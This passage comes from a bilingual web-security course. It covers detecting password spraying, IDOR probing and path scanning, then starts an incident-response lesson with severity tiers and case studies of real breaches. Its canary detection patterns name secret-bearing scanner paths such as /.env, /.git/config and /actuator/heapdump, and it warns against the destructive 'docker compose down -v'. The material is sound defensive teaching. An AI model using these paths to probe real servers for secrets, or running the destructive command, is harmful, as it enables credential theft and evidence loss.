<p>Hai lưu ý thực chiến bên Spring Boot: (1) luôn khoá chặt <code>/actuator/**</code> chỉ cho mạng nội bộ hoặc quyền quản trị để bot quét đường dẫn <code>/actuator/env</code> hay <code>/actuator/heapdump</code> không rút được biến môi trường hay bộ nhớ; và (2) tuyệt đối không đưa giá trị vô hạn như email người dùng hay URL ngẫu nhiên vào nhãn (<em>tag</em>) của metric Prometheus (lỗi <em>high cardinality</em> sẽ làm tràn RAM Prometheus — hãy để chi tiết IP/user/path trong log JSON có cấu trúc, còn nhãn metric chỉ giữ mức gọn như <code>reason="bad_credentials"</code>).</p>

<p><strong>Bốn biến thể nâng cao mà phỏng vấn hay hỏi sâu:</strong></p>
<ul>
<li><strong>Low-and-slow attacks (Tấn công chậm và rải rác):</strong> Kẻ xấu có kinh nghiệm cố ý nằm dưới ngưỡng 1 phút bằng cách chỉ gửi 1–2 request mỗi phút qua hàng loạt proxy dân cư xoay vòng. Cách khắc phục là <strong>phát hiện đa cửa sổ (multi-window detection)</strong> (cùng lúc theo dõi 1 phút + 1 giờ + 24 giờ) kết hợp tín hiệu hành vi như nhảy đột ngột quốc gia/nhà mạng (ASN) hoặc di chuyển bất khả thi (<em>impossible travel</em>).</li>
<li><strong>Detection as Code (Phát hiện dưới dạng mã — Sigma / PromQL / LogQL):</strong> Các đội trưởng thành không bấm tay từng luật cảnh báo trên giao diện web. Họ lưu quy tắc phát hiện trong Git (dạng YAML của Prometheus/Loki hoặc chuẩn <strong>Sigma</strong> dùng chung nhiều SIEM), duyệt qua Pull Request và chạy unit test bằng log tấn công giả lập — đúng tinh thần các script Demo 1–4 của bài này.</li>
<li><strong>Canary tokens &amp; honey routes (Thẻ mồi và tuyến đường bẫy):</strong> Đặt sẵn một đường dẫn giả không ai dùng (như <code>/api/internal-export-v0</code>) hoặc một khoá API mồi nằm trong tệp cấu hình bẫy tạo ra bẫy dây có tỷ lệ cảnh báo giả gần như bằng 0: hễ có truy cập là chắc chắn có người đang trinh sát hoặc đã lọt vào bên trong.</li>
<li><strong>Edge WAF vs. Phát hiện ở tầng ứng dụng:</strong> Tường lửa ứng dụng ở lớp biên (WAF như Cloudflare, AWS WAF, ModSecurity) hoặc công cụ VPS như <code>fail2ban</code> / <code>CrowdSec</code> cực giỏi chặn bot quét HTTP ồn ào và <a href="/courses/ddos-protection">lưu lượng DDoS</a> trước khi chạm tới Node.js. Tuy nhiên, WAF <em>không thể biết</em> <code>user-101</code> có phải chủ đơn hàng <code>#1005</code> hay không, cũng không biết JWT vừa bị thu hồi sau khi đổi mật khẩu — nên <strong>phát hiện ở tầng ứng dụng</strong> vẫn không thể thay thế cho IDOR, dùng lại phiên hay lạm dụng nghiệp vụ.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<p>Ở doanh nghiệp phần mềm chuyên nghiệp, phát hiện tấn công được vận hành như một hệ thống sống có quy trình đo lường rõ ràng, không phải vài dòng script viết xong rồi bỏ quên:</p>
<ul>
<li><strong>Đường ống log &amp; chỉ số tập trung:</strong> Log ở lớp biên (Cloudflare / ALB / nginx) và log JSON ứng dụng được đẩy liên tục qua Fluent Bit, Grafana Alloy hoặc OpenTelemetry về Loki + Grafana, OpenSearch/Elasticsearch, Datadog hoặc hệ thống SIEM (đọc thêm <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>, <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a> và <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>). Khi chạy nhiều instance/container song song, không đếm bằng <code>Map</code> trong RAM từng tiến trình Node.js mà đặt bộ đếm cửa sổ trượt dùng chung trong Redis hoặc tính tập trung ngay tại hệ thống log/metric.</li>
<li><strong>Vệ sinh cảnh báo (alert hygiene) &amp; đo độ chính xác:</strong> Hằng tuần hoặc hằng tháng, đội vận hành soát lại xem bao nhiêu cảnh báo dẫn tới hành động thật và bao nhiêu là báo giả. Bất kỳ quy tắc nào kêu liên tục mà không ai xử lý sẽ được chỉnh lại ngưỡng hoặc xoá bỏ, và <em>mọi</em> cảnh báo đang bật đều phải gắn kèm một <strong>runbook (sổ tay xử lý)</strong> cụ thể (nội dung của <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a> và khoá <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>).</li>
<li><strong>Diễn tập kiểm tra cảm biến (purple-team fire drill):</strong> Sau khi triển khai quy tắc phát hiện mới (hoặc định kỳ hằng tháng trên môi trường staging), kỹ sư chạy một kịch bản thử an toàn giống Demo 1 để xác minh trọn chuỗi từ dòng log đến tin nhắn Slack/PagerDuty vẫn hoạt động — tránh tuyệt đối cái bẫy cảm biến chết âm thầm như vụ Equifax 2017.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Hệ thống production đột ngột tăng mạnh mã HTTP 401 và 403 trong log — bạn làm sao phân biệt đó là lỗi bug sau khi deploy hay đang bị tấn công?"</strong><br><em>Gợi ý trả lời ngắn:</em> Đầu tiên đối chiếu mốc thời gian deploy gần nhất và mã lỗi chi tiết (đổi nhầm JWT secret hay lỗi cookie frontend sẽ khiến <code>401</code> bùng phát đều trên gần như mọi user và mọi IP ngay sau bản phát hành). Tiếp theo tách theo các trục: 1 IP thử nhiều tài khoản khác nhau là password spraying; 1 user đã đăng nhập quét liên tiếp nhiều ID tài nguyên gây <code>403</code> là dò IDOR; còn nếu thấy chuỗi <code>401</code> theo sau bởi <code>200 OK</code> thì phải xử lý khẩn ngay.</li>
<li><strong>"Vì sao cơ chế khoá tài khoản sau 5 lần nhập sai mật khẩu không phát hiện được Password Spraying, và bạn phát hiện nó bằng cách nào?"</strong><br><em>Gợi ý trả lời ngắn:</em> Password spraying chỉ thử 1–2 mật khẩu phổ biến lên hàng trăm tài khoản khác nhau, nên mỗi tài khoản chỉ ghi nhận 1–2 lần sai — chưa bao giờ chạm ngưỡng khoá 5 lần. Cách phát hiện là đếm <em>số tài khoản thất bại khác nhau trên từng IP tin cậy</em> trong cửa sổ trượt, kết hợp theo dõi bất thường tổng <code>401</code> toàn hệ thống (bắt botnet nhiều IP), và đảm bảo trích đúng IP thật sau reverse proxy.</li>
<li><strong>"Bạn thiết kế cảnh báo bảo mật thế nào cho một đội backend nhỏ để không rơi vào 'mệt mỏi cảnh báo' (alert fatigue)?"</strong><br><em>Gợi ý trả lời ngắn:</em> Chia thành 3 tầng nghiêm trọng (báo cáo gộp hằng ngày cho tiếng ồn <code>404</code> từ bot quét Internet; kênh nhóm có gộp trùng và cooldown cho hành vi dò tìm dai dẳng vào endpoint thật; báo động khẩn chỉ cho tín hiệu nghi xâm nhập độ tin cậy cao như chuỗi <code>401</code> rồi <code>200 OK</code>). Gắn <code>requestId</code> và runbook vào từng cảnh báo, tuyệt đối không đẩy token/mật khẩu lên chat, và rà soát cắt bỏ luật nhiễu định kỳ.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-9-2-phat-hien/01-detect-401-403-spikes.mjs</code> và quan sát cả 3 cảnh báo nổ đúng (<code>PASSWORD_SPRAYING</code>, <code>IDOR_OR_AUTHZ_PROBING</code>, <code>GLOBAL_401_SPIKE</code>) trong khi Pha 1 giữ nguyên <code>0</code> cảnh báo. Tiếp theo, thêm luật thứ 4 trong hàm <code>record401</code> bắn <code>SINGLE_ACCOUNT_BRUTE_FORCE</code> khi cùng một cặp <code>(ip, email)</code> sai 3 lần, viết thêm Pha 5 gửi 3 lần sai mật khẩu cho <code>binh@fpt.demo</code> rồi chạy lại.</li>
<li>Chạy <code>node chay/sec-9-2-phat-hien/02-detect-path-scanning.mjs</code> để so sánh body <code>404</code> hở đường dẫn vs <code>404</code> an toàn. Thêm một biểu thức regex mới vào mảng <code>CANARY_PATTERNS</code> để bắt <code>/backup.sql</code> (hoặc mọi đuôi <code>.sql</code> / <code>.zip</code>) rồi chạy lại để xác nhận <code>SENSITIVE_PATH_CANARY_PROBE</code> nổ thêm cho <code>/backup.sql</code>.</li>
<li>Chạy <code>node chay/sec-9-2-phat-hien/03-alert-engine-dedup-and-triage.mjs</code>. Quan sát cách 15 bản cảnh báo brute force trùng lặp bị gộp gọn trong khi lần đăng nhập <code>200 OK</code> thứ 21 lập tức nâng cấp lên <code>CRITICAL</code>. Thử đổi <code>COOLDOWN_MS</code> từ <code>300_000</code> xuống <code>3_000</code> rồi chạy lại để thấy nhiều cảnh báo <code>MEDIUM</code> hơn được gửi kèm chỉ số <code>suppressedDuplicates</code> khác 0.</li>
<li>Chạy <code>node chay/sec-9-2-phat-hien/04-nginx-log-analyzer.mjs</code>. Thêm 5 dòng log JSON giả lập từ một IP mới <code>198.51.100.200</code> gọi <code>/api/login</code> nhận <code>401</code> với các giá trị <code>xff</code> giả khác nhau rồi chạy lại để kiểm chứng báo cáo tự động gắn cờ cả <code>401_SPIKE(5)</code> lẫn <code>XFF_SPOOFING_ATTEMPT</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả 4 script thoát sạch với mã 0 trên máy bạn, luật <code>SINGLE_ACCOUNT_BRUTE_FORCE</code> mới thêm nổ đúng ở script 01, <code>/backup.sql</code> kích hoạt cảnh báo canary ở script 02, và IP bạn thêm mới hiện đủ cờ ở script 04. Bước tiếp theo: khi báo động <code>CRITICAL</code> đó đánh thức bạn lúc nửa đêm, 30 phút đầu cần làm gì — học tiếp <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3 — Xử lý sự cố cho đội nhỏ</a>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Dwell time (Thời gian ẩn náu)</span><span class="v">Khoảng thời gian từ lúc kẻ tấn công đột nhập thành công tới lúc đội phòng thủ phát hiện ra sự cố.</span></div>
<div class="kv"><span class="k">False positive / Alert fatigue (Báo giả / Mệt mỏi cảnh báo)</span><span class="v">Hành vi bình thường bị gắn nhầm là tấn công; quá nhiều báo giả khiến kỹ sư tắt thông báo và bỏ lỡ tấn công thật.</span></div>
<div class="kv"><span class="k">Sliding window (Cửa sổ trượt)</span><span class="v">Khoảng thời gian trôi liên tục (như 60 giây gần nhất) để đếm sự kiện mượt mà, tránh điểm mù ở ranh giới chuyển phút.</span></div>
<div class="kv"><span class="k">Password spraying vs. Credential stuffing (Rải mật khẩu vs. Nhồi cặp lộ)</span><span class="v">Spraying thử 1–2 mật khẩu phổ biến lên nhiều tài khoản; stuffing bắn cặp email/mật khẩu bị lộ (mỗi tài khoản thử 1 lần), thường phân tán qua nhiều IP và đẩy tỉ lệ <code>401</code> lên cao.</span></div>
<div class="kv"><span class="k">Path scanning (Quét đường dẫn / Dò thư mục)</span><span class="v">Dùng công cụ tự động thử hàng loạt đường dẫn ẩn, tệp sao lưu và trang quản trị (<code>/.env</code>, <code>/.git/config</code>, <code>/wp-login.php</code>).</span></div>
<div class="kv"><span class="k">Canary / Honey route (Đường dẫn bẫy mồi)</span><span class="v">Đường dẫn hoặc khoá mồi không người dùng thật nào chạm vào, biến mọi lượt truy cập thành tín hiệu tấn công gần như không báo giả.</span></div>
<div class="kv"><span class="k">Deduplication &amp; Cooldown (Gộp trùng &amp; Thời gian nghỉ)</span><span class="v">Gom nhiều lần kích hoạt cùng một luật và tác nhân thành một thông báo duy nhất trong một khoảng thời gian để tránh bão cảnh báo.</span></div>
<div class="kv"><span class="k">Event correlation (Tương quan sự kiện)</span><span class="v">Nối nhiều sự kiện liên quan theo thời gian — như 20 lần <code>401</code> tiếp nối bằng 1 lần <code>200 OK</code> — để phát hiện dấu hiệu xâm nhập độ tin cậy cao.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Ghi log có cấu trúc nhưng không phát hiện và cảnh báo vẫn vi phạm <strong>A09:2025 Security Logging and Alerting Failures</strong> — log chỉ còn giá trị kể lại chuyện sau khi đã mất dữ liệu.</li>
<li>Phân tách rạch ròi tín hiệu <code>401</code>/<code>403</code>: cặp <code>(ip, account)</code> cho brute force trực diện, số tài khoản khác nhau theo IP cho password spraying, tỉ lệ <code>401</code> cao &amp; bất thường tổng <code>401</code> phân tán cho credential stuffing và botnet, và số đường dẫn <code>403</code> khác nhau theo <code>userId</code> cho dò IDOR/đặc quyền.</li>
<li>Luôn lấy IP thật an toàn từ reverse proxy tin cậy (ghi đè <code>X-Forwarded-For &#36;remote_addr</code> hoặc dùng <code>&#36;proxy_add_x_forwarded_for</code> + Express <code>trust proxy</code> đúng số tầng, hoặc tắt <code>trust proxy</code> và đọc thẳng <code>X-Real-IP</code>; đứng sau Cloudflare/CDN thì cấu hình <code>ngx_http_realip_module</code>) — tuyệt đối không gom theo IP loopback hay tin mù quáng <code>X-Forwarded-For</code>.</li>
<li>Bắt máy quét đường dẫn bằng cách kết hợp <strong>đợt tăng số đường dẫn <code>404</code> khác nhau theo IP</strong> với <strong>mẫu bẫy mồi canary</strong> (<code>/.env</code>, <code>/.git/config</code>, <code>/actuator/env</code>), đồng thời trả phản hồi <code>404</code> đồng nhất không làm lộ đường dẫn máy chủ.</li>
<li>Chống mệt mỏi cảnh báo bằng 3 tầng nghiêm trọng, gộp trùng + cooldown, tin nhắn chat chỉ chứa siêu dữ liệu (không lộ token), và luật tương quan chuỗi thất bại–thành công (<code>401</code> &rarr; <code>200 OK</code> = <code>CRITICAL</code>).</li>
<li>Đọc thêm các khoá liên quan: <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>, <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a>, <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>, <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>, <a href="/courses/nginx">Nginx</a> và <a href="/courses/spring-boot">Spring Boot</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A09 Security Logging and Alerting Failures</span><span class="lc-sub">Tài liệu chính thức OWASP Top 10:2025 giải thích vì sao cảnh báo (Alerting) đứng ngang hàng với ghi log bảo mật.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Hướng dẫn thực chiến nên ghi những sự kiện xác thực, phân quyền và kiểm dữ liệu nào để có thể phát hiện tấn công.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Vocabulary_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Vocabulary Cheat Sheet</span><span class="lc-sub">Bộ từ vựng chuẩn hoá tên sự kiện bảo mật (authn, authz, session, input validation) giúp viết quy tắc phát hiện gọn và nhất quán.</span></span>
</a>
<a class="link-card" href="https://nginx.org/en/docs/http/ngx_http_log_module.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Nginx — ngx_http_log_module</span><span class="lc-sub">Tham chiếu cấu hình access log định dạng JSON với escape=json, remote_addr và request_id trên VPS.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-boot/reference/actuator/metrics.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Spring Boot — Actuator &amp; Micrometer Metrics</span><span class="lc-sub">Hướng dẫn chính thức xuất các bộ đếm sự kiện bảo mật từ Spring Boot sang Prometheus và Alertmanager.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — node:http</span><span class="lc-sub">Module HTTP tích hợp sẵn 0 phụ thuộc được dùng trong các lab phát hiện tấn công cục bộ trên 127.0.0.1.</span></span>
</a>
</div>
`,
    },
    {
      title: "9.3 — Incident response for a small team|||9.3 — Xử lý sự cố cho đội nhỏ",
      slug: "sec-9-3-ung-pho",
      type: "LESSON",
      isFreePreview: true,
      description: "Quy trình xử lý sự cố thực chiến cho đội 1–5 người: giữ bằng chứng SHA-256, cách ly có mục tiêu, xoay khoá không gián đoạn và khẩn cấp, thông báo minh bạch và rút kinh nghiệm không đổ lỗi.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Lesson 9.3 · Logging, monitoring &amp; incident response</span>
<h2>The first 30 minutes after an alarm decide whether a leak becomes a disaster</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a> you built clean structured logs, and in <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a> you wired detection rules so a <code>CRITICAL</code> alert wakes you up the moment an attack begins. Now it is 2:14 AM and your phone just buzzed. What do you actually type first — and what must you <strong>never</strong> do in panic? This lesson gives a 1–5 person team (a solo VPS owner, a university capstone group like SWP391, or a backend squad during OJT) a concrete, repeatable <strong>incident response</strong> playbook aligned with <strong>NIST SP 800-61</strong> and <strong>OWASP Top 10:2025</strong> (<code>A09:2025 Security Logging and Alerting Failures</code>). By the end, you will run four live local Node.js scripts on <code>127.0.0.1</code> to: preserve SHA-256-verified evidence before touching live state, execute surgical <strong>containment</strong> without taking down healthy routes, perform both zero-downtime <code>kid</code> <strong>key rotation</strong> and emergency session revocation, draft leak-safe <strong>user notifications</strong>, and run a <strong>blameless post-mortem</strong> that turns one outage into permanent automated guardrails.</p>

<h3>1. Incident response for a 1–5 person team: fight the fire in order without erasing evidence</h3>
<p>Think of a live security incident like <strong>a burst water pipe under your kitchen sink at 2 AM</strong>. You do not grab a mop and start polishing the tiles while water is still gushing out (patching code beautifully while an attacker still holds a live session token). At the same time, you do not smash the whole cabinet and throw away the broken pipe before taking a photo (blindly running <code>docker compose down -v</code> or rebooting your VPS), because without seeing <em>where</em> the crack happened, the exact same leak will flood the room again ten minutes later. The right sequence is calm and mechanical: <strong>photograph the scene (preserve evidence) &rarr; shut the main valve (containment) &rarr; swap the broken valve and keys (key rotation &amp; eradication) &rarr; dry out and tell affected neighbours (recovery &amp; notification) &rarr; install a pressure gauge so it never bursts again (post-mortem).</strong></p>
<p>Notice how real this is for a small stack running Next.js + Express + PostgreSQL + Redis + nginx inside Docker on a single VPS, or a student team shipping a capstone project. You do not have a 24/7 Security Operations Center (SOC) with twenty analysts. There are two or three developers on Discord or Slack. When an alert fires — or a teammate whispers <em>"I accidentally pushed <code>.env</code> to a public GitHub repo five minutes ago"</em> — the biggest enemy is <strong>uncoordinated panic</strong>: one person restarts Docker wiping container logs, another force-pushes Git thinking the secret disappeared, and nobody rotates the database password or checks whether any data left the server.</p>
<p><strong>What if you panic and run <code>docker compose down -v</code> or reboot the VPS right away?</strong> You lose in-memory process state, active network sockets, temporary files dropped by an attacker inside the container layer, and any logs that were not shipped off-host. Worse, restarting a container does <em>not</em> invalidate a leaked JWT signing secret, does <em>not</em> fix an IDOR route, and does <em>not</em> revoke a stolen database password — so the attacker simply reconnects five seconds after the container comes back up, except now you are completely blind.</p>
<p>To prevent panic, security engineering follows a structured lifecycle codified in <strong>NIST SP 800-61</strong> (the classic flow of Preparation &rarr; Detection &amp; Analysis &rarr; Containment, Eradication &amp; Recovery &rarr; Post-Incident Activity, updated in Rev. 3 to align with the NIST Cybersecurity Framework 2.0 functions). Adapted for a 1–5 developer team, it fits cleanly into six concrete steps:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Phase 1</span><span class="lz-t">Preparation (before any incident)</span><span class="lz-d">Keep a secret inventory (where each key lives and how to rotate it), a 1-page runbook, off-host logs (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>), and tested backups (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4</a>).</span></div>
<div class="lz-step"><span class="lz-k">Phase 2</span><span class="lz-t">Detection &amp; Triage (0–10 min)</span><span class="lz-d">Confirm a real attack vs. noise (<a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>), assign severity (<code>SEV-1</code> to <code>SEV-3</code> — see table below), and appoint one <strong>Incident Commander (IC)</strong> (the single coordinator who owns the checklist and assigns tasks so teammates do not collide).</span></div>
<div class="lz-step"><span class="lz-k">Phase 3</span><span class="lz-t">Evidence &amp; Containment (5–20 min)</span><span class="lz-d">Export logs and save SHA-256 hashes off-host <em>first</em>, then stop active damage with the narrowest lock (revoke session, block IP, pause the vulnerable route, or isolate the container).</span></div>
<div class="lz-step"><span class="lz-k">Phase 4</span><span class="lz-t">Key Rotation &amp; Eradication</span><span class="lz-d">Rotate every exposed or reachable credential (JWT, DB/Redis, cloud/API, SSH/CI), patch the root bug, and clean up leftover malicious files or rogue accounts.</span></div>
<div class="lz-step"><span class="lz-k">Phase 5</span><span class="lz-t">Recovery &amp; Notification</span><span class="lz-d">Restore service from clean builds, monitor closely for re-entry, and notify affected users (plus legal/privacy owners if personal data was exposed).</span></div>
<div class="lz-step"><span class="lz-k">Phase 6</span><span class="lz-t">Blameless Post-Mortem (48–72 h)</span><span class="lz-d">Write the UTC timeline, run 5 Whys to fix system gaps instead of blaming people, and add automated CI tests (<a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Lesson 11.3</a>).</span></div>
</div>

<p><strong>How do <code>SEV-1</code>, <code>SEV-2</code>, and <code>SEV-3</code> differ?</strong> During Phase 2 (Triage), use this three-tier table — it is the exact decision logic implemented in <code>classifyIncident</code> in Demo 3 later in this lesson:</p>
<table>
<thead>
<tr><th>Severity</th><th>Criteria (when to pick this level)</th><th>Immediate response</th><th>Concrete example</th></tr>
</thead>
<tbody>
<tr><td><code>SEV-1</code> (Critical)</td><td>User/business data has already been exfiltrated, <strong>or</strong> the attacker has active root/host or database access.</td><td>Appoint an IC and open a War Room within 15 min; preserve evidence &amp; contain immediately; prepare user notice and legal/privacy review if PII is exposed.</td><td>A stolen session exported 42 customer records from <code>/api/invoices/export</code>, or an attacker gained shell access on the VPS / PostgreSQL admin access.</td></tr>
<tr><td><code>SEV-2</code> (High)</td><td>A vulnerability was actively exploited <strong>or</strong> a secret/key leaked, with <strong>no confirmed data exfiltration</strong> yet.</td><td>Appoint an IC and open a War Room within 30 min; rotate leaked secrets immediately, contain the route, and audit logs to confirm whether data was touched.</td><td>A teammate pushed <code>.env</code> containing <code>JWT_SECRET</code> to a public GitHub repo, or an IDOR bug was exploited on a test record, with no confirmed bulk export yet.</td></tr>
<tr><td><code>SEV-3</code> (Low / Noise)</td><td>Harmless automated scans or blocked probes — no exploit succeeded, no secret leaked, and no data was accessed.</td><td>No War Room or user notification required; record the event in the daily security digest and verify blocks/rate limits held.</td><td>An automated bot scanned <code>/.env</code> and <code>/wp-login.php</code> and every request returned <code>404</code> or was blocked at the edge.</td></tr>
</tbody>
</table>

<div class="note-ct"><strong>Lessons from real student production incidents:</strong> Three documented security fixes in a real student web project running in production show how each phase of incident response plays out in actual code:
<ul>
<li><strong>Broken session revocation (15/11/2026):</strong> Changing or resetting a password (or an admin changing a role) already incremented <code>roleVersion</code> in the database, yet four REST endpoints — including <code>/auth/refresh</code> — never compared the JWT's <code>roleVersion</code> against the database. An attacker holding a leaked token could keep calling APIs and refreshing new tokens for up to 30 days. The fix added a shared check returning <code>401 SESSION_REVOKED</code> across all four entry points plus <code>POST /auth/logout-all</code> and database tests proving old tokens truly die.</li>
<li><strong>Build-time vs. runtime key rotation (02/07/2026):</strong> A third-party GIPHY key baked into the frontend via <code>NEXT_PUBLIC_GIPHY_API_KEY</code> was exposed to browsers and broke when a public beta fallback key was revoked (403). Moving the call behind a backend proxy holding the key as a runtime environment variable made <strong>key rotation as fast as restarting a container — zero frontend rebuild required</strong>.</li>
<li><strong>Cleaning up historical artifacts after patching (14/11/2026):</strong> After fixing two presigned-upload routes so active content (HTML/SVG/JS/XML) is forced to <code>application/octet-stream</code> and verifying object ownership (<code>403 KEY_NOT_OWNED</code>), the incident record explicitly noted that files uploaded <em>before</em> the patch still sat in the bucket with their old <code>Content-Type</code> — reminding us that <strong>eradication</strong> means auditing leftover objects/data, not only merging a pull request.</li>
</ul>
</div>

<h3>2. The attacker's angle: real breaches where slow containment, missed rotations, or hidden disclosures made everything worse</h3>
<p>When attackers break into a system, they rely on two predictable human mistakes: teams either <strong>miss a derived key</strong> during cleanup (letting the attacker walk back in weeks later), or leadership <strong>hides the breach</strong> hoping nobody notices. Four widely documented real-world incidents illustrate every pillar of this lesson:</p>
<ul>
<li><strong>Uber (2016 — hidden breach &amp; illegal cover-up):</strong> Attackers obtained credentials stored in a private GitHub repository belonging to engineers and accessed cloud storage holding records of tens of millions of riders and drivers. Instead of disclosing the breach promptly, Uber's security leadership concealed the incident and paid the attackers through a bug-bounty channel to delete the data. When the cover-up surfaced in 2017, the company faced heavy regulatory penalties and its former chief security officer was later convicted in federal court (2022–2023). <em>Defence lesson:</em> hiding a breach destroys user trust and creates far worse legal consequences than disclosing honestly and early.</li>
<li><strong>GitHub / Heroku / Travis CI OAuth token theft (April 2022):</strong> Attackers compromised OAuth user tokens maintained by Heroku and Travis CI integrations and abused them to clone private GitHub repositories across dozens of organizations. GitHub, Heroku, and npm responded rapidly by revoking affected OAuth tokens in bulk, notifying impacted organizations directly, and publishing a transparent technical timeline so teams could audit access logs and rotate any secrets found inside downloaded repositories. <em>Defence lesson:</em> when an integration token leaks, assume every repository or secret that token could read may also be compromised and rotate down the chain.</li>
<li><strong>CircleCI (January 2023 — ecosystem-wide secret rotation):</strong> Malware deployed on an engineer's laptop stole an active session cookie capable of generating production tokens, exposing customer secrets stored in the CI platform. CircleCI issued an urgent security alert in early January 2023 advising all customers to rotate every secret stored in CircleCI (API tokens, SSH deploy keys, OAuth credentials) and published a detailed root-cause report on tightening session binding and hardware-backed authentication. <em>Defence lesson:</em> whether a small team survives a third-party breach in 30 minutes or suffers for two weeks depends entirely on whether you kept an accurate <strong>secret inventory</strong> beforehand.</li>
<li><strong>Cloudflare (November 2023 — re-entry via unrotated credentials after the Okta incident):</strong> Following an earlier breach at identity provider Okta, an attacker accessed Cloudflare's internal Atlassian (Confluence/Jira) servers using a service account and access tokens that had not been completely rotated during the initial response. Cloudflare detected the intrusion, isolated the affected systems, executed a massive credential rotation across thousands of internal secrets, confirmed customer production traffic on its global edge network was unaffected, and published a thorough technical post-mortem. <em>Defence lesson:</em> partial key rotation is an open backdoor — missing a single service account or stale token invites a second intrusion weeks later.</li>
</ul>

<h3>3. Containment and evidence preservation: stop the bleeding before touching the scene (Demo 1)</h3>
<p>The first operational rule of incident response is <strong>preserve evidence before mutating live state, then contain with the smallest <em>blast radius</em> (the number of users or features disrupted by your defensive action) that actually stops the attack</strong>. If one compromised user account is abusing <code>/api/invoices/export</code>, you do not need to pull the power cord on the entire VPS and kick out all paying customers. Think of containment as a four-rung ladder — start at the lowest rung that completely stops the attacker, and escalate only when the threat is wider:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Level 1 — Account &amp; Session</span><span class="lz-v">Lock the compromised account (<code>locked = true</code>), increment <code>sessionVersion</code>, and delete active sessions in Redis/DB. <em>Blast radius:</em> 1 account. Use for account takeover or single-user IDOR abuse.</span></div>
<div class="lz-layer"><span class="lz-k">Level 2 — IP &amp; Feature Kill-Switch</span><span class="lz-v">Block the attacker IP/CIDR at Cloudflare or <code>nginx</code>, and flip a runtime <strong>kill-switch</strong> (an on/off feature flag in Redis or config that immediately disables one vulnerable endpoint with <code>503</code> without redeploying the app). <em>Blast radius:</em> 1 feature; login, homepage, and healthy routes keep serving users.</span></div>
<div class="lz-layer"><span class="lz-k">Level 3 — Container / Network Isolation</span><span class="lz-v">Disconnect a suspected compromised container from the public network (or stop it) while keeping its filesystem and logs intact (<code>docker logs</code>, <code>docker diff</code>, <code>docker commit</code> to a forensic image) instead of running <code>docker rm -f</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Level 4 — Full Maintenance Mode</span><span class="lz-v">Switch <code>nginx</code> to serve a static <code>503 Service Unavailable</code> page and shut off write access to PostgreSQL/Redis. Use immediately for suspected Remote Code Execution (RCE), database compromise, or ransomware (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4</a>).</span></div>
</div>

<p><strong>How do you preserve evidence cleanly in 60 seconds?</strong> Before restarting anything, export the relevant structured logs (from both <code>nginx</code> and your app) into a separate evidence directory and compute a <strong>SHA-256 cryptographic hash</strong> (digital fingerprint). <strong>Critical caveat:</strong> SHA-256 only detects tampering if the expected hash is stored somewhere the attacker <em>cannot</em> overwrite. If both the log files and <code>SHA256SUMS.txt</code> remain on the same compromised VPS (even after <code>chmod 444</code>, which root can undo), an attacker with access can edit the log and recompute the hash so the integrity check still passes! Always immediately copy <code>SHA256SUMS.txt</code> (and ideally the evidence bundle) off-host to a clean machine, paste the hashes into your private incident channel, sign <code>SHA256SUMS.txt</code> with an offline key, or upload the archive to write-once <strong>WORM / Object Lock</strong> storage (see Section 8's <em>Chain of Custody &amp; Immutable Evidence Storage</em>). On a Docker VPS, a minimal safe capture looks like this (illustrative bash commands, not executed in this lesson):</p>

<pre><code class="language-bash"><span class="tok-comment"># Illustrative VPS evidence-capture commands (not executed in this lesson)</span>
mkdir -p /var/evidence/INC-2026-1130-01
<span class="tok-comment"># 1. Snapshot container logs and filesystem changes BEFORE stopping or restarting</span>
